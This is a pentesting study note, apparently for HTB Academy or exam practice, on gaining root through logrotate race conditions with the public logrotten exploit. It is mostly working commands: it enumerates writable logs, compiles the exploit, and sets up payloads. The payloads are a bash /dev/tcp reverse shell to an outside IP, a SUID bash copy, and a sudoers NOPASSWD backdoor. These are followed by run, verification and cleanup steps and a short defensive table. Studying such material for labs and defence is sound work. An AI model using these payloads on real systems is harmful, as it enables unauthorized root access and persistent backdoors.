# 📜 10_Logrotate
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

#

> [!TLDR]
> **WHEN:** A user has write access to a log file that is rotated by root via a vulnerable version of `logrotate`.
>
> **FLOW:** ENUMERATE → IDENTIFY WRITABLE LOG → CHECK VERSION/MODE → DEPLOY LOGROTTEN → TRIGGER ROTATION → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `logrotate --version` → `find /var/log -writable` → `cat /etc/logrotate.conf`
>
> **GOAL:** Execute arbitrary commands as `root` by exploiting a race condition during the log rotation process.

---

## 🎯 OBJECTIVE

Exploit race conditions in `logrotate` (notably CVE-2011-1548 / `logrotten`) to execute arbitrary commands with root privileges. When `logrotate` runs as root and processes a log file writable by a lower-privileged user, the user can swap the log file with a symlink or malicious payload just before rotation, hijacking the root-level operation.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Check logrotate version for known vulnerabilities
logrotate --version

# Find all writable files in /var/log
find /var/log -type f -writable 2>/dev/null

# Check for writable log directories
find /var/log -type d -writable 2>/dev/null
```

## Manual

### Version Analysis

```bash
logrotate --version
```

> [!CHECK]  
> **Historically vulnerable versions:**
> 
> - `3.8.6`
> - `3.11.0`
> - `3.15.0`
> - `3.18.0`
> *(Note: Modern distros backport patches, so version alone isn't definitive, but highly suspicious in CTFs).*

### Configuration Analysis

```bash
# Check main configuration
cat /etc/logrotate.conf

# Identify rotation modes (create vs compress)
grep -E "create|compress" /etc/logrotate.conf | grep -v "#"

# Check specific service configurations
ls -la /etc/logrotate.d/
cat /etc/logrotate.d/*
```

### Cron & Execution Context

```bash
# Verify logrotate runs as root
cat /etc/cron.daily/logrotate
ls -la /etc/cron.d/ | grep logrotate

# Check last rotation status to predict next run
cat /var/lib/logrotate.status
```

> [!CHECK]  
> **Prerequisites for success:**
> 1. You have **write permissions** to a log file being rotated.
> 2. `logrotate` runs as **root** (usually via cron).
> 3. The configuration uses `create` or `compress` modes.

---

# 🧭 02 — DECISION TREE

```text
                     WRITABLE LOG FOUND
                          │
                          ▼
                 Is logrotate vulnerable?
                 (Check version / behavior)
                          │
                         YES
                          │
                          ▼
                 Check logrotate.conf mode
                    │           │
                   CREATE      COMPRESS
                    │           │
                    ▼           ▼
              Use logrotten   Use logrotten
              (default)       (-c flag)
                    │           │
                    └─────┬─────┘
                          ▼
                 Craft payload (shell/suid/sudoers)
                          │
                          ▼
                 Execute logrotten & wait for cron
                 (or manually trigger if permitted)
                          │
                          ▼
                        ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — `create` Mode Exploitation

> [!WHEN]  
> The logrotate configuration uses the `create` directive to generate a new log file after rotation.

### PREPARE EXPLOIT

```bash
# Clone and compile logrotten
git clone https://github.com/whotwagner/logrotten.git
cd logrotten
gcc logrotten.c -o logrotten
```

### CRAFT PAYLOAD

```bash
# Option A: Reverse Shell
echo 'bash -i >& /dev/tcp/10.10.14.55/1222 0>&1' > payload

# Option B: SUID Bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > payload

# Option C: Sudoers Backdoor
echo 'echo "$(whoami) ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers' > payload
```

### EXECUTE

```bash
# 1. Start listener on attacker machine
nc -nlvp 1222

# 2. Run logrotten against the writable log
./logrotten -p ./payload /var/log/dpkg.log

# 3. Wait for cron execution, or force it if you have partial sudo:
# sudo logrotate -f /etc/logrotate.conf
```

---

## Attack Vector 2 — `compress` Mode Exploitation

> [!WHEN]  
> The logrotate configuration uses the `compress` directive instead of `create`.

### EXECUTE

```bash
# Use the -c flag to target compress mode
./logrotten -c -p ./payload /var/log/target.log
```

> [!WARNING]  
> The exploit must match the exact mode defined in the `logrotate.conf` for the target file, otherwise the race condition will fail to trigger.

---

## Attack Vector 3 — HTB Academy Lab Context

> [!WHEN]  
> Operating in a controlled lab environment where the goal is specific file extraction rather than a full shell.

### EXECUTE

```bash
# 1. Transfer and compile on target
scp -r logrotten/ user@target:~/
ssh user@target
cd logrotten && gcc -o logrotten logrotten.c

# 2. Create payload to extract flag
echo "cat /root/flag.txt > /home/user/flag.txt" > payload

# 3. Ensure log has content to trigger rotation
echo "test" >> /home/user/backups/access.log

# 4. Trigger exploit
./logrotten /home/user/backups/access.log -p payload

# 5. Read extracted data
cat /home/user/flag.txt
```

---

# 🧪 04 — VERIFICATION

After the cron job executes or manual trigger completes:

```bash
# For reverse shell
# Check listener for incoming root connection

# For SUID binary
ls -la /tmp/rootbash
/tmp/rootbash -p

# For sudoers
sudo -l
sudo su
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore modified files and remove backdoors where the engagement requires cleanup.

### Restore Sudoers

```bash
# Remove the malicious line from /etc/sudoers
sudo sed -i '/NOPASSWD:ALL/d' /etc/sudoers
```

### Remove SUID Binary

```bash
sudo rm /tmp/rootbash
```

### Restore Log File

```bash
# Remove any leftover payload files
rm ~/logrotten/payload
rm ~/logrotten/logrotten
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LOGROTATE EXPLOITATION
│
├── Writable log in /var/log?
│      └── YES → Check /etc/logrotate.conf
│
├── Vulnerable version or behavior?
│      └── YES → Prepare logrotten
│
├── Mode = create?
│      └── YES → ./logrotten -p payload /path/to/log
│
├── Mode = compress?
│      └── YES → ./logrotten -c -p payload /path/to/log
│
└── Payload executed?
       └── YES → Verify root → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check version|`logrotate --version`|
|Find writable logs|`find /var/log -type f -writable 2>/dev/null`|
|Check config mode|`grep -E "create\|compress" /etc/logrotate.conf`|
|Compile logrotten|`gcc logrotten.c -o logrotten`|
|Exploit (create)|`./logrotten -p ./payload /path/to/log`|
|Exploit (compress)|`./logrotten -c -p ./payload /path/to/log`|
|Force rotation (if allowed)|`sudo logrotate -f /etc/logrotate.conf`|
|Check rotation history|`cat /var/lib/logrotate.status`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Writable log files|File integrity monitoring (FIM) on `/var/log`|Restrict log directory permissions (`chmod 750`)|
|Logrotten execution|Auditd rules on `execve` for `logrotate`|Update `logrotate` to patched versions|
|Race condition abuse|Unexpected symlink creation in `/var/log`|Use `su` directive in logrotate to drop privileges|
|SUID/Sudoers abuse|Periodic audits of `/etc/sudoers` and SUID binaries|Restrict `logrotate` postrotate scripts|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "logrotate exists."**
> 
> The vulnerability is **the intersection of a writable log file, a privileged rotation process, and a race condition in how the new file is created or compressed.**

> [!TLDR]  
> **1. Find writable log → 2. Verify logrotate mode/version → 3. Compile logrotten → 4. Set payload → 5. Wait for cron (or force) → 6. Verify root → 7. Clean up.**

> [!WARNING]  
> **Timing is critical.** If the cron job runs daily, you may need to wait or find a way to artificially inflate the log file size to trigger an early rotation if the configuration allows it. Always verify the `create` vs `compress` mode before running the exploit.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

